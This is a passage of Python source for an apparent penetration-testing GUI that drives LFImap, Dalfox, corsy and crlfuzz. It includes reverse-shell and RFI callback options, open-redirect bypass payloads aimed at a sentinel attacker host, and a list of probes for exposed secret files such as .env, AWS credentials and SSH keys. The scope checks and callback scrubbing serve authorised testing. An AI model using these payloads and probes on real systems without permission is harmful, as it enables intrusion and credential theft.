        self.lfi_cb_rev = ttk.Checkbutton(cbf, text="Reverse shell (-x)",
                                          variable=self.lfi_revshell)
        self.lfi_cb_rev.grid(row=0, column=1, sticky="w", padx=8)
        lh = ttk.Frame(cbf)
        lh.grid(row=1, column=0, columnspan=3, sticky="w", pady=(2, 0))
        ttk.Label(lh, text="lhost:").pack(side="left")
        self.lfi_lhost = ttk.Entry(lh, width=16)
        self.lfi_lhost.pack(side="left", padx=3)
        ttk.Label(lh, text="lport:").pack(side="left")
        self.lfi_lport = ttk.Entry(lh, width=7)
        self.lfi_lport.pack(side="left", padx=3)
        self.lfi_cb_status = ttk.Label(cbf, text="", wraplength=640, justify="left")
        self.lfi_cb_status.grid(row=2, column=0, columnspan=3, sticky="w", pady=(3, 0))
        o3 = ttk.Frame(self.lfi_adv.body)
        o3.grid(row=1, column=0, sticky="ew", pady=2)
        ttk.Label(o3, text="Extra args:").pack(side="left")
        self.lfi_extra = ttk.Entry(o3)
        self.lfi_extra.pack(side="left", fill="x", expand=True, padx=4)
        self.lfi_quick = tk.BooleanVar(value=False)
        ttk.Checkbutton(o3, text="Quick (-q)",
                        variable=self.lfi_quick).pack(side="left", padx=4)
        self.lfi_adv.track(self.lfi_rfi)
        self.lfi_adv.track(     # lhost/lport are only used by the reverse shell
            self.lfi_revshell, self.lfi_lhost, self.lfi_lport,
            value=lambda: self.lfi_revshell.get() and (self.lfi_lhost.get().strip(),
                                                       self.lfi_lport.get().strip()))
        self.lfi_adv.track(self.lfi_quick)
        self.lfi_adv.track(self.lfi_extra)
        btn = ttk.Button(tab, text="Run LFImap", command=self.start_lfimap)
        btn.grid(row=7, column=0, sticky="w", padx=4, pady=4)
        self.run_buttons.append(btn)
        self.outputs["lfimap"] = self._make_output(tab)
        self._refresh_lfi_callback_ui()

    def _refresh_lfi_callback_ui(self):
        """Enable the callback widgets only when settings permit it; keep the
        status line and the checkboxes honest otherwise."""
        if not hasattr(self, "lfi_cb_status"):
            return
        allowed = self.gopts.get("lfi_allow_callbacks", False)
        state = "normal" if allowed else "disabled"
        for wdg in (self.lfi_cb_rfi, self.lfi_cb_rev, self.lfi_lhost, self.lfi_lport):
            try:
                wdg.configure(state=state)
            except tk.TclError:
                pass
        if allowed:
            host = self.gopts.get("oob_host", "").strip()
            txt = "Callbacks ENABLED in settings. " + (
                f"Callback host: {host}" if host else
                "Set a Callback host in Settings for RFI payloads.")
        else:
            self.lfi_rfi.set(False)
            self.lfi_revshell.set(False)
            txt = ("Callbacks DISABLED — only local techniques run; no out-of-band "
                   "traffic. Enable in Settings → Global request settings.")
        self.lfi_cb_status.configure(text=txt)

    def _scrub_lfi_callbacks(self, args, w):
        """Strip any out-of-band LFImap flag (and its value) unless callbacks are
        allowed in settings. This is the hard guarantee, independent of the UI."""
        if self.gopts.get("lfi_allow_callbacks", False):
            return args, False
        with_val = {"--lhost", "--lport", "--callback"}
        bare = {"-r", "--rfi", "-x", "--exploit", "-a", "--all"}
        out, removed, skip = [], [], False
        for a in args:
            if skip:
                skip = False
                removed.append(a)
                continue
            key = a.split("=", 1)[0]
            if key in with_val:
                removed.append(a)
                if "=" not in a:
                    skip = True
                continue
            if key in bare:
                removed.append(a)
                continue
            out.append(a)
        if removed:
            self.append(w, f"[safety] LFImap callbacks disabled — removed: "
                           f"{' '.join(removed)}\n")
        return out, bool(removed)

    def start_lfimap(self):
        reqfile = self.lfi_reqfile.get().strip()
        urlfile = self.lfi_urlfile.get().strip()
        url = self.lfi_url.get().strip()
        if not (reqfile or urlfile or url):
            messagebox.showwarning("Input", "Provide a URL, a request file, or a URL list.")
            return
        if reqfile and not os.path.isfile(reqfile):
            messagebox.showwarning("Input", "Request file not found.")
            return
        if urlfile and not os.path.isfile(urlfile):
            messagebox.showwarning("Input", "URL list file not found.")
            return
        if url and not reqfile and not urlfile and not is_url(url.replace("PWN", "1")):
            messagebox.showwarning("Input", "Enter a valid target URL.")
            return
        self._launch(self.run_lfimap, self.outputs["lfimap"], ())

    def run_lfimap(self):
        w = self.outputs["lfimap"]
        if not self.require(w, "lfimap"):
            return
        allowed = self.gopts.get("lfi_allow_callbacks", False)
        reqfile = self.lfi_reqfile.get().strip()
        urlfile = self.lfi_urlfile.get().strip()
        url = self.lfi_url.get().strip()
        host = ""
        cmd = ["lfimap"]
        if reqfile:
            cmd += ["-R", reqfile]
            parsed = self._parse_request_file(reqfile)
            if parsed:
                host = parsed["host"]
        elif urlfile:
            urlfile = self._scope_filter_file(urlfile, w)
            if not urlfile:
                self.append(w, "[scope] No in-scope URLs in the URL list — aborting.\n")
                return
            cmd += ["-F", urlfile]
        else:
            tgt = url if url.startswith("http") else "http://" + url
            cmd += ["-U", tgt]
            host = urlsplit(tgt.replace("PWN", "1")).hostname or ""
            data = self.lfi_data.get().strip()
            if data:
                cmd += ["-D", data]
            if self.lfi_method.get() != "GET":
                cmd += ["-M", self.lfi_method.get()]
        if host and not self._active_scope_ok(host, w):
            self.append(w, f"[scope] {host} is out of scope — aborting.\n")
            return
        techs = [flag for code, (flag, _l, _d) in self.LFI_LOCAL_TECHNIQUES.items()
                 if self.lfi_tech[code].get()]
        callback_req = []
        if self.lfi_rfi.get():
            callback_req += ["-r"]
        if self.lfi_revshell.get():
            callback_req += ["-x"]
            if self.lfi_lhost.get().strip():
                callback_req += ["--lhost", self.lfi_lhost.get().strip()]
            if self.lfi_lport.get().strip():
                callback_req += ["--lport", self.lfi_lport.get().strip()]
        cb_host = self.gopts.get("oob_host", "").strip()
        if allowed and self.lfi_rfi.get() and cb_host:
            callback_req += ["--callback", cb_host]
        callback_clean, _ = self._scrub_lfi_callbacks(callback_req, w)
        if not allowed and not techs:
            self.append(w, "[!] No local technique selected; defaulting to "
                           "heuristics + PHP filter.\n")
            techs = ["-heur", "-f"]
        cmd += techs + callback_clean
        if self.gopts["cookie"].strip():
            cmd += ["-C", self.gopts["cookie"].strip()]
        if self._proxy_url():
            cmd += ["-P", self._proxy_url()]
        for h in self._all_headers():
            if h.lower().startswith("cookie:"):
                continue   # already sent via -C
            cmd += ["-H", h]
        if self.lfi_quick.get():
            cmd += ["-q"]
        extra = self.lfi_extra.get().strip()
        if extra:
            try:
                extra_tokens = shlex.split(extra)
            except ValueError:
                extra_tokens = extra.split()
            extra_tokens, _ = self._scrub_lfi_callbacks(extra_tokens, w)
            cmd += extra_tokens
        self.append(w, f"[*] Callbacks: "
                    f"{'ALLOWED' if allowed else 'DISABLED (local techniques only)'}\n")
        self.update_status("lfimap running ...")
        self.run_stream(cmd, w)
        self.append(w, "\n[+] lfimap finished.\n")
        self.update_status("lfimap done.")

    # ---- Dalfox ---- #
    def _build_dalfox_subtab(self, nb):
        tab = ttk.Frame(nb, padding=8)
        nb.add(tab, text="XSS · Dalfox")
        tab.columnconfigure(1, weight=1)
        ttk.Label(tab, text="Target URL (XSS; include params, e.g. "
                            "https://site/search?q=test):").grid(
            row=0, column=0, columnspan=3, sticky="w", padx=4, pady=(4, 0))
        self.dalfox_url = ttk.Entry(tab)
        self.dalfox_url._gr_input = True
        self.dalfox_url.grid(row=1, column=0, columnspan=3, sticky="ew", padx=4, pady=2)
        mrow = ttk.Frame(tab)
        mrow.grid(row=2, column=0, columnspan=3, sticky="ew", padx=4)
        ttk.Label(mrow, text="Method:").pack(side="left")
        self.dalfox_method = ttk.Combobox(mrow, state="readonly", width=7,
                                          values=["GET", "POST"])
        self.dalfox_method.set("GET")
        self.dalfox_method.pack(side="left", padx=4)
        ttk.Label(mrow, text="POST data:").pack(side="left", padx=(8, 2))
        self.dalfox_data = ttk.Entry(mrow)
        self.dalfox_data.pack(side="left", fill="x", expand=True)
        frow = ttk.LabelFrame(tab, text="…or load a URL list file (dalfox file)",
                              padding=6)
        frow.grid(row=3, column=0, columnspan=3, sticky="ew", padx=4, pady=4)
        frow.columnconfigure(1, weight=1)
        ttk.Label(frow, text="URL list:").grid(row=0, column=0, sticky="w")
        self.dalfox_file = tk.StringVar()
        ttk.Entry(frow, textvariable=self.dalfox_file).grid(row=0, column=1,
                                                            sticky="ew", padx=4)
        ttk.Button(frow, text="Browse…", command=lambda: self._choose_file(
            self.dalfox_file, [("URL list", "*.txt"), ("All files", "*")],
            "Choose a URL list")).grid(row=0, column=2)
        self.dalfox_adv = Advanced(tab)
        self.dalfox_adv.grid(row=5, column=0, columnspan=3, sticky="ew", padx=4)
        self.dalfox_adv.body.columnconfigure(0, weight=1)
        o1 = ttk.Frame(self.dalfox_adv.body)
        o1.grid(row=0, column=0, sticky="w", pady=2)
        ttk.Label(o1, text="Workers:").pack(side="left")
        self.dalfox_workers = tk.IntVar(value=40)
        ttk.Spinbox(o1, from_=1, to=200, width=5,
                    textvariable=self.dalfox_workers).pack(side="left", padx=4)
        self.dalfox_wafevasion = tk.BooleanVar(value=True)
        ttk.Checkbutton(o1, text="--waf-evasion",
                        variable=self.dalfox_wafevasion).pack(side="left", padx=6)
        self.dalfox_followredirect = tk.BooleanVar(value=False)
        ttk.Checkbutton(o1, text="--follow-redirects",
                        variable=self.dalfox_followredirect).pack(side="left")
        bl = ttk.Frame(tab)
        bl.grid(row=4, column=0, columnspan=3, sticky="ew", padx=4, pady=2)
        ttk.Label(bl, text="Blind XSS callback (optional, -b):").pack(side="left")
        self.dalfox_blind = ttk.Entry(bl)
        self.dalfox_blind.pack(side="left", fill="x", expand=True, padx=4)
        o3 = ttk.Frame(self.dalfox_adv.body)
        o3.grid(row=1, column=0, sticky="ew", pady=2)
        ttk.Label(o3, text="Extra args:").pack(side="left")
        self.dalfox_extra = ttk.Entry(o3)
        self.dalfox_extra.pack(side="left", fill="x", expand=True, padx=4)
        for item in (self.dalfox_workers, self.dalfox_wafevasion,
                     self.dalfox_followredirect, self.dalfox_extra):
            self.dalfox_adv.track(item)
        btn = ttk.Button(tab, text="Run Dalfox", command=self.start_dalfox)
        btn.grid(row=7, column=0, sticky="w", padx=4, pady=4)
        self.run_buttons.append(btn)
        self.outputs["dalfox"] = self._make_output(tab)

    def start_dalfox(self):
        f = self.dalfox_file.get().strip()
        url = self.dalfox_url.get().strip()
        if not (f or url):
            messagebox.showwarning("Input", "Provide a URL or a URL list file.")
            return
        if f and not os.path.isfile(f):
            messagebox.showwarning("Input", "URL list file not found.")
            return
        if url and not f and not is_url(url):
            messagebox.showwarning("Input", "Enter a valid target URL.")
            return
        self._launch(self.run_dalfox, self.outputs["dalfox"], ())

    def _dalfox_v3(self):
        """dalfox 3.x (Rust rewrite) replaced `dalfox url|file ... -w N` with
        `dalfox scan [-i file] ... --workers N`; the old syntax errors out."""
        _rc, out = self._sh(["dalfox", "--version"], timeout=10)
        m = re.search(r'dalfox\s+v?(\d+)\.\d+', out, re.I)
        return bool(m and int(m.group(1)) >= 3)

    def run_dalfox(self):
        w = self.outputs["dalfox"]
        if not self.require(w, "dalfox"):
            return
        f = self.dalfox_file.get().strip()
        url = self.dalfox_url.get().strip()
        host = ""
        v3 = self._dalfox_v3()
        cmd = ["dalfox"] + (["scan"] if v3 else [])
        if f:
            f = self._scope_filter_file(f, w)
            if not f:
                self.append(w, "[scope] No in-scope URLs in the URL list — aborting.\n")
                return
            cmd += ["-i", "file", f] if v3 else ["file", f]
        else:
            tgt = url if url.startswith("http") else "http://" + url
            cmd += [tgt] if v3 else ["url", tgt]
            host = urlsplit(tgt).hostname or ""
        if host and not self._active_scope_ok(host, w):
            self.append(w, f"[scope] {host} is out of scope — aborting.\n")
            return
        outdir = self.state["outdir"] or self._new_outdir(host or "dalfox")
        out = os.path.join(outdir, "dalfox.txt")
        cmd += ["--workers" if v3 else "-w", str(self.dalfox_workers.get()),
                "--no-color", "-o", out]
        if self.dalfox_method.get() == "POST":
            cmd += ["-X", "POST"]
        data = self.dalfox_data.get().strip()
        if data:
            cmd += ["-d", data]
        if self.dalfox_wafevasion.get():
            cmd += ["--waf-evasion"]
        if self.dalfox_followredirect.get():
            cmd += ["--follow-redirects"]
        blind = self.dalfox_blind.get().strip()
        if blind:
            cmd += ["-b", blind]
        extra = self.dalfox_extra.get().strip()
        if extra:
            try:
                cmd += shlex.split(extra)
            except ValueError:
                cmd += extra.split()
        cmd = self.augment(cmd, "dalfox")
        self.update_status("dalfox running ...")
        self.run_stream(cmd, w)
        self.append(w, f"\n[+] dalfox finished -> {out}\n")
        self.update_status("dalfox done.")

    # ================================================================== #
    # Vulnerability pages (CORS · CRLF · Open Redirect · SSRF · Secrets · Exposure)
    # ================================================================== #
    # Common redirect-sink parameter names, used when a URL carries no params.
    REDIRECT_PARAMS = ["url", "next", "redirect", "redirect_url", "redir", "return",
                       "returnUrl", "return_url", "dest", "destination", "target",
                       "goto", "continue", "r", "u", "link", "out", "view", "to"]
    # Common SSRF-sink parameter names.
    SSRF_PARAMS = ["url", "uri", "u", "path", "dest", "redirect", "next", "data",
                   "file", "host", "port", "to", "out", "view", "dir", "show",
                   "site", "callback", "target", "domain", "feed", "page", "proxy",
                   "fetch", "resource", "load", "image", "img", "api", "endpoint",
                   "src", "img_url", "link", "open", "continue", "background",
                   "returnUrl", "devUrl", "referenceUrl", "callbackUrl", "sourceUrl",
                   "webhookUrl", "importUrl", "fetchUrl", "targetUrl"]
    # Sensitive paths probed by the Exposure module -> what the BODY of a real
    # copy must contain (a bytes regex, re.M). Matched against the body only:
    # headers made weak needles match everywhere ('=' in "charset=utf-8",
    # ':' in any header), and catch-all pages that echo the request path made
    # needles like "phpinfo" match their own URL. TEXT = no fixed format, so
    # require a non-empty, non-HTML body; EMPTY_OK = may legitimately be empty.
    _ENV_RX = rb'^\s*(?:export\s+)?[A-Za-z_][A-Za-z0-9_]*\s*=\s*\S'
    EXPOSURE_PATHS = {
        ".env": _ENV_RX, ".env.local": _ENV_RX, ".env.bak": _ENV_RX,
        ".env.prod": _ENV_RX,
        ".git/config": rb'^\s*\[core\]', ".git/HEAD": rb'\A(?:ref: refs/|[0-9a-f]{40}\s*\Z)',
        ".gitignore": "TEXT",
        ".svn/entries": rb'\A(?:\d+\s*$|<\?xml[^>]*>\s*<wc-entries)',
        ".hg/hgrc": rb'^\s*\[(?:paths|ui|extensions|hooks)\]',
        ".DS_Store": rb'\A\x00\x00\x00\x01Bud1',
        "config.php.bak": rb'<\?php', "config.php~": rb'<\?php',
        "wp-config.php.bak": rb'<\?php', "configuration.php.bak": rb'<\?php',
        "backup.zip": rb'\APK\x03\x04', "backup.tar.gz": rb'\A\x1f\x8b',
        "backup.sql": rb'(?i)(?:CREATE TABLE|INSERT INTO|-- MySQL dump|-- PostgreSQL database dump)',
        "db.sql": rb'(?i)(?:CREATE TABLE|INSERT INTO|-- MySQL dump|-- PostgreSQL database dump)',
        "dump.sql": rb'(?i)(?:CREATE TABLE|INSERT INTO|-- MySQL dump|-- PostgreSQL database dump)',
        "database.sql": rb'(?i)(?:CREATE TABLE|INSERT INTO|-- MySQL dump|-- PostgreSQL database dump)',
        ".htpasswd": rb'^[^:\s<>]+:(?:\$apr1\$|\$2[aby]\$|\{SHA\}|\$[156]\$|[./0-9A-Za-z]{13}\s*$)',
        ".htaccess": rb'(?im)^\s*(?:RewriteEngine|RewriteRule|RewriteCond|Deny from|Allow from|'
                     rb'Require |Options |<IfModule|<Files|AuthType|AuthUserFile|ErrorDocument|'
                     rb'Header |DirectoryIndex|SetEnv)',
        "phpinfo.php": rb'PHP Version \d', "info.php": rb'PHP Version \d',
        "server-status": rb'Apache Server Status for',
        "web.config": rb'<configuration[\s>]',
        ".aws/credentials": rb'(?i)^\s*aws_access_key_id\s*=',
        "id_rsa": rb'-----BEGIN [A-Z ]*PRIVATE KEY-----',
        ".ssh/id_rsa": rb'-----BEGIN [A-Z ]*PRIVATE KEY-----',
        ".npmrc": rb'^\s*(?:registry|//\S+:_authToken|_auth|_authToken|always-auth|email)\s*=',
        ".dockerenv": "EMPTY_OK",
        "docker-compose.yml": rb'^services:\s*$',
        ".vscode/sftp.json": rb'"(?:host|remotePath)"\s*:',
        "sftp-config.json": rb'"(?:host|remote_path)"\s*:',
        ".gitlab-ci.yml": rb'^(?:stages|script|image|variables|before_script|include):',
        ".travis.yml": rb'^(?:language|script|install|dist|os|jobs|matrix):',
        ".bash_history": "TEXT",
        "composer.lock": rb'"packages"\s*:\s*\[',
        "package-lock.json": rb'"lockfileVersion"\s*:',
        "yarn.lock": rb'^# (?:yarn lockfile|THIS IS AN AUTOGENERATED FILE)',
    }

    # ---- shared helpers ---- #
    def _tmp_list(self, lines, suffix=".txt"):
        f = tempfile.NamedTemporaryFile("w", suffix=suffix, delete=False)
        f.write("\n".join(lines) + "\n")
        f.close()
        return f.name

    def _rand_token(self, n=10):
        return "gr" + "".join(random.choices(string.ascii_lowercase + string.digits, k=n))

    def _set_param(self, url, key, value):
        """Return url with query param `key` set to `value` (added if absent)."""
        parts = urlsplit(url if url.startswith("http") else "http://" + url)
        params = parse_qsl(parts.query, keep_blank_values=True)
        if any(k == key for k, _ in params):
            newp = [(k, value if k == key else v) for k, v in params]
        else:
            newp = params + [(key, value)]
        q = urlencode(newp)
        return f"{parts.scheme}://{parts.netloc}{parts.path}" + (f"?{q}" if q else "")

    def _vuln_url_input(self, nb, title, label):
        tab = ttk.Frame(nb, padding=8)
        nb.add(tab, text=title)
        box = self._mini_targets(
            tab, label,
            [("Load found URLs", lambda: self._fill(box, self.state["urls"])),
             ("Load live URLs",
              lambda: self._fill(box, self.state.get("live_urls", [])))])
        return tab, box

    # ---- CORS (corsy) ---- #
    def _build_cors_subtab(self, nb):
        tab, self.cors_input = self._vuln_url_input(
            nb, "CORS", "URLs to test for CORS misconfiguration (corsy):")
        opt = ttk.Frame(tab)
        opt.grid(row=3, column=0, columnspan=4, sticky="w", padx=4, pady=2)
        ttk.Label(opt, text="Threads:").pack(side="left")
        self.cors_threads = tk.IntVar(value=5)
        ttk.Spinbox(opt, from_=1, to=50, width=5,
                    textvariable=self.cors_threads).pack(side="left", padx=4)
        btn = ttk.Button(tab, text="Scan CORS", command=self.start_cors)
        btn.grid(row=4, column=0, sticky="w", padx=4, pady=4)
        self.run_buttons.append(btn)
        self.outputs["cors"] = self._make_output(tab)

    def start_cors(self):
        urls = [u for u in self._lines_from(self.cors_input) if is_url(u)]
        urls = self.scope_filter(urls, self.outputs["cors"])
        if not urls:
            messagebox.showwarning("Input", "No valid in-scope URLs.")
            return
        self._launch(self.run_cors, self.outputs["cors"], (urls,))

    def run_cors(self, urls):
        w = self.outputs["cors"]
        if not self.require(w, "corsy"):
            return
        outdir = self.state["outdir"] or self._new_outdir(
            re.sub(r'^https?://', '', urls[0]).split("/")[0])
        infile = self._tmp_list(urls)
        out = os.path.join(outdir, "corsy_cors.txt")
        # corsy reads its input file (-i) only when stdin is a TTY; under a
        # subprocess it reads URLs from stdin, so feed them that way.
        cmd = f"corsy -t {int(self.cors_threads.get())} < {shlex.quote(infile)}"
        self.update_status(f"corsy: {len(urls)} URL(s) ...")
        self.run_stream(cmd, w, shell=True, outfile=out)
        self.append(w, f"\n[+] CORS scan done -> {out}\n")
        self.update_status("CORS scan done.")
        try:
            os.unlink(infile)
        except OSError:
            pass

    # ---- CRLF (crlfuzz) ---- #
    def _build_crlf_subtab(self, nb):
        tab, self.crlf_input = self._vuln_url_input(
            nb, "CRLF", "URLs to test for CRLF injection (crlfuzz):")
        opt = ttk.Frame(tab)
        opt.grid(row=3, column=0, columnspan=4, sticky="w", padx=4, pady=2)
        ttk.Label(opt, text="Concurrency:").pack(side="left")
        self.crlf_conc = tk.IntVar(value=20)
        ttk.Spinbox(opt, from_=1, to=100, width=5,
                    textvariable=self.crlf_conc).pack(side="left", padx=4)
        ttk.Label(opt, text="Method:").pack(side="left")
        self.crlf_method = ttk.Combobox(opt, state="readonly", width=7,
                                        values=["GET", "POST"])
        self.crlf_method.set("GET")
        self.crlf_method.pack(side="left", padx=4)
        btn = ttk.Button(tab, text="Scan CRLF", command=self.start_crlf)
        btn.grid(row=4, column=0, sticky="w", padx=4, pady=4)
        self.run_buttons.append(btn)
        self.outputs["crlf"] = self._make_output(tab)

    def start_crlf(self):
        urls = [u for u in self._lines_from(self.crlf_input) if is_url(u)]
        urls = self.scope_filter(urls, self.outputs["crlf"])
        if not urls:
            messagebox.showwarning("Input", "No valid in-scope URLs.")
            return
        self._launch(self.run_crlf, self.outputs["crlf"], (urls,))

    def run_crlf(self, urls):
        w = self.outputs["crlf"]
        if not self.require(w, "crlfuzz"):
            return
        outdir = self.state["outdir"] or self._new_outdir(
            re.sub(r'^https?://', '', urls[0]).split("/")[0])
        infile = self._tmp_list(urls)
        out = os.path.join(outdir, "crlfuzz.txt")
        cmd = ["crlfuzz", "-l", infile, "-c", str(self.crlf_conc.get()), "-o", out,
               "-s"]   # silent: only [VLN] lines (else one [ERR] per payload)
        if self.crlf_method.get() == "POST":
            cmd += ["-X", "POST"]
        cmd = self.augment(cmd, "crlfuzz")
        self.update_status(f"crlfuzz: {len(urls)} URL(s) ...")
        self.run_stream(cmd, w)
        self.append(w, f"\n[+] CRLF scan done -> {out}\n")
        self.update_status("CRLF scan done.")
        try:
            os.unlink(infile)
        except OSError:
            pass

    # ---- Open Redirect (built-in scanner) ---- #
    def _build_openredirect_subtab(self, nb):
        tab, self.oredir_input = self._vuln_url_input(
            nb, "Open Redirect",
            "URLs to test for open redirect. Each payload is shown as it runs; "
            "off-site redirects are flagged [VULN].\n"
            "Params are auto-fuzzed; or put FUZZ yourself:")
        opt = ttk.Frame(tab)
        opt.grid(row=3, column=0, columnspan=4, sticky="w", padx=4, pady=2)
        ttk.Label(opt, text="Concurrency:").pack(side="left")
        self.oredir_conc = tk.IntVar(value=30)
        ttk.Spinbox(opt, from_=1, to=200, width=5,
                    textvariable=self.oredir_conc).pack(side="left", padx=4)
        btn = ttk.Button(tab, text="Scan Open Redirect",
                         command=self.start_openredirect)
        btn.grid(row=4, column=0, sticky="w", padx=4, pady=4)
        self.run_buttons.append(btn)
        self.outputs["openredirect"] = self._make_output(tab)

    def _fuzzify_urls(self, urls):
        """Produce FUZZ-marked URLs: one per existing param, else per common
        redirect param. run_openredirect swaps FUZZ for each payload.
        Returns {fuzz_url: original value of the fuzzed param ('' if none)}."""
        out = {}
        for u in urls:
            if "FUZZ" in u:
                out.setdefault(u, "")
                continue
            parts = urlsplit(u if u.startswith("http") else "http://" + u)
            params = parse_qsl(parts.query, keep_blank_values=True)
            base = f"{parts.scheme}://{parts.netloc}{parts.path}"
            if params:
                for i in range(len(params)):
                    q = urlencode([(k, "FUZZ" if j == i else v)
                                   for j, (k, v) in enumerate(params)], safe="")
                    out.setdefault(f"{base}?{q}", params[i][1])
            else:
                for p in self.REDIRECT_PARAMS[:6]:
                    out.setdefault(f"{base}?{p}=FUZZ", "")
        return dict(sorted(out.items()))

    @staticmethod
    def _oredir_allowlist_payloads(orig, attacker):
        """Payloads that keep the param's original (allowed) URL or host in the
        value but send the browser elsewhere. Beats allowlists that only check
        "contains" / "starts with" (e.g. url.includes(allowed))."""
        if not re.match(r'^(?:https?:)?//|^[A-Za-z0-9-]+(?:\.[A-Za-z0-9-]+)+(?:[/:?]|$)', orig):
            return []
        ohost = urlsplit(orig if "//" in orig else "//" + orig).hostname or ""
        enc = quote(orig, safe=":/?=.@-_~%")
        pl = [f"https://{attacker}/?{enc}", f"https://{attacker}/%23{enc}"]
        if ohost:
            pl += [f"https://{ohost}.{attacker}/", f"https://{ohost}@{attacker}/"]
        return pl

    def start_openredirect(self):
        urls = [u for u in self._lines_from(self.oredir_input) if is_url(u)]
        urls = self.scope_filter(urls, self.outputs["openredirect"])
        if not urls:
            messagebox.showwarning("Input", "No valid in-scope URLs.")
            return
        self._launch(self.run_openredirect, self.outputs["openredirect"], (urls,))

    # Payload templates: {H} is the redirect target host we try to reach. A
    # response that redirects off-site to that host (or any host that isn't the
    # target) confirms the open redirect.
    _OREDIR_PAYLOAD_TMPL = [
        "//{H}@google.com/%2f..", "///google.com/%2f..", "///{H}@google.com/%2f..",
        "////google.com/%2f..", "https://google.com/%2f..", "https://{H}@google.com/%2f..",
        "/https://google.com/%2f..", "/https://{H}@google.com/%2f..",
        "//google.com/%2f%2e%2e", "//{H}@google.com/%2f%2e%2e", "///google.com/%2f%2e%2e",
        "///{H}@google.com/%2f%2e%2e", "////google.com/%2f%2e%2e",
        "/http://{H}", "/http:/{H}", "/https:/%5c{H}/", "/https://%09/{H}",
        "/https://%5c{H}", "/https:///{H}/%2e%2e", "/https:///{H}/%2f%2e%2e",
        "/https://{H}", "/https://{H}/", "/https://{H}/%2e%2e", "/https://{H}/%2e%2e%2f",
        "/https://{H}/%2f%2e%2e", "/https://{H}/%2f..", "/https://{H}//", "/https:{H}",
        "/%09/{H}", "/%2f%2f{H}", "/%5c{H}", "/.{H}", "//%09/{H}", "//%5c{H}",
        "///%09/{H}", "///%5c{H}", "////%09/{H}", "////%5c{H}",
        "/////{H}", "/////{H}/", "////\\;@{H}", "////{H}/",
        "https://{H}", "//{H}", "http://{H}", "{H}", "//{H}/%2e%2e%2f",
    ]

    def _redirect_probe(self, url, timeout=10):
        """Send one request WITHOUT following redirects. Return
        (status_code, redirect_url) where redirect_url is curl's absolute
        resolution of the Location header ('' if none). Honours proxy/headers."""
        cmd = ["curl", "-s", "-k", "-g", "-o", os.devnull,
               "-w", "%{http_code} %{redirect_url}",
               "--max-time", str(timeout)]
        if self._proxy_url():
            cmd += ["-x", self._proxy_url()]
        for h in self._all_headers():
            cmd += ["-H", h]
        cmd.append(url)
        try:
            r = subprocess.run(cmd, capture_output=True, text=True,
                               timeout=timeout + 3)
        except (subprocess.SubprocessError, OSError):
            return "", ""
        parts = (r.stdout or "").strip().split(" ", 1)
        code = parts[0] if parts and parts[0].isdigit() else ""
        redir = parts[1].strip() if len(parts) > 1 else ""
        return code, redir

    @staticmethod
    def _is_offsite(target_host, redirect_url):
        """True if redirect_url points at a host that isn't the target host or
        a sub/parent of it — i.e. an exploitable open redirect."""
        if not redirect_url:
            return False, ""
        rhost = (urlsplit(redirect_url).hostname or "").lower()
        thost = (target_host or "").lower()
        if not rhost:
            return False, rhost
        off = rhost != thost \
            and not rhost.endswith("." + thost) \
            and not thost.endswith("." + rhost)
        return off, rhost

    def run_openredirect(self, urls):
        from concurrent.futures import ThreadPoolExecutor, as_completed
        w = self.outputs["openredirect"]
        if not self.require(w, "curl"):
            return
        outdir = self.state["outdir"] or self._new_outdir(
            re.sub(r'^https?://', '', urls[0]).split("/")[0])
        out = os.path.join(outdir, "openredirect.txt")
        host = self.gopts.get("oob_host", "").strip()
        # Sentinel external host used when no Callback host is configured; any
        # redirect to it (or any off-site host) proves the vuln.
        attacker = host or "evil-redirect-check.example"
        if host:
            self.append(w, f"[*] Redirect target = Callback host: {attacker}\n")
        else:
            self.append(w, "[*] No Callback host set (Settings -> Global request "
                           f"settings); using sentinel host '{attacker}'. Any "
                           "off-site redirect is still flagged.\n")
        payloads = [p.replace("{H}", attacker) for p in self._OREDIR_PAYLOAD_TMPL]
        fuzzed = self._fuzzify_urls(urls)
        jobs = []
        for fu, orig in fuzzed.items():
            thost = (urlsplit(fu).hostname or "").lower()
            for p in payloads + self._oredir_allowlist_payloads(orig, attacker):
                jobs.append((fu.replace("FUZZ", p), thost, p))
        total = len(jobs)
        self.append(w, f"[*] {len(fuzzed)} fuzz-URL(s) x {len(payloads)}+ payload(s) "
                       f"= {total} request(s)\n\n")
        self.update_status(f"Open redirect: 0/{total} ...")

        # Only a redirect to a host the payload controls proves the bug. Any
        # other cross-host 3xx (app.x.com -> sso.x.com/login, or a CDN) is
        # normal behaviour and was being reported as [VULN].
        controlled = {attacker.lower(), "google.com"}

        def probe(job):
            test_url, thost, _payload = job
            if self.stop_requested:
                return None
            code, redir = self._redirect_probe(test_url)
            off = False
            if code.startswith("3"):
                off, rhost = self._is_offsite(thost, redir)
                off = off and any(rhost == c or rhost.endswith("." + c)
                                  for c in controlled)
            return (test_url, code, redir, off)

        hits, log_lines, done = [], [], 0
        workers = max(1, min(int(self.oredir_conc.get()), 50))
        with ThreadPoolExecutor(max_workers=workers) as ex:
            futs = [ex.submit(probe, j) for j in jobs]
            try:
                for fut in as_completed(futs):
                    res = fut.result()
                    done += 1
                    if res is not None:
                        test_url, code, redir, off = res
                        if off:
                            line = f"[VULN] {test_url}  ->  {redir}"
                            hits.append(line)
                        else:
                            line = (f"  [{code or '---'}] {test_url}"
                                    + (f"  -> {redir}" if redir else ""))
                        log_lines.append(line)
                        self.append(w, line + "\n")
                    if done % 20 == 0 or done == total:
                        self.update_status(f"Open redirect: {done}/{total} "
                                           f"({len(hits)} vuln) ...")
                    if self.stop_requested:
                        for f in futs:
                            f.cancel()
                        break
            except KeyboardInterrupt:
                for f in futs:
                    f.cancel()
        try:
            with open(out, "w") as f:
                if hits:
                    f.write("# VULNERABLE (off-site redirects)\n")
                    f.write("\n".join(hits) + "\n\n")
                f.write("# all probes\n" + "\n".join(log_lines) + "\n")
        except OSError as e:
            self.append(w, f"[!] Could not write {out}: {e}\n")
        self.append(w, f"\n[+] Open redirect scan done — {len(hits)} vulnerable "
                       f"of {done} probe(s) -> {out}\n")
        if hits:
            self.append(w, "--- Confirmed open redirects ---\n"
                        + "\n".join(hits) + "\n")
        self.update_status(f"Open redirect done: {len(hits)} vulnerable.")

    # ---- SSRF (callbacks, filter bypasses, cloud metadata, internal probes) ---- #
    def _build_ssrf_subtab(self, nb):
        tab, self.ssrf_input = self._vuln_url_input(
            nb, "SSRF", "URLs to test for SSRF (params injected with a callback):")
        opt = ttk.Frame(tab)
        opt.grid(row=3, column=0, columnspan=4, sticky="w", padx=4, pady=2)
        ttk.Label(opt, text="Callback:").pack(side="left")
        self.ssrf_mode = ttk.Combobox(opt, state="readonly", width=22,
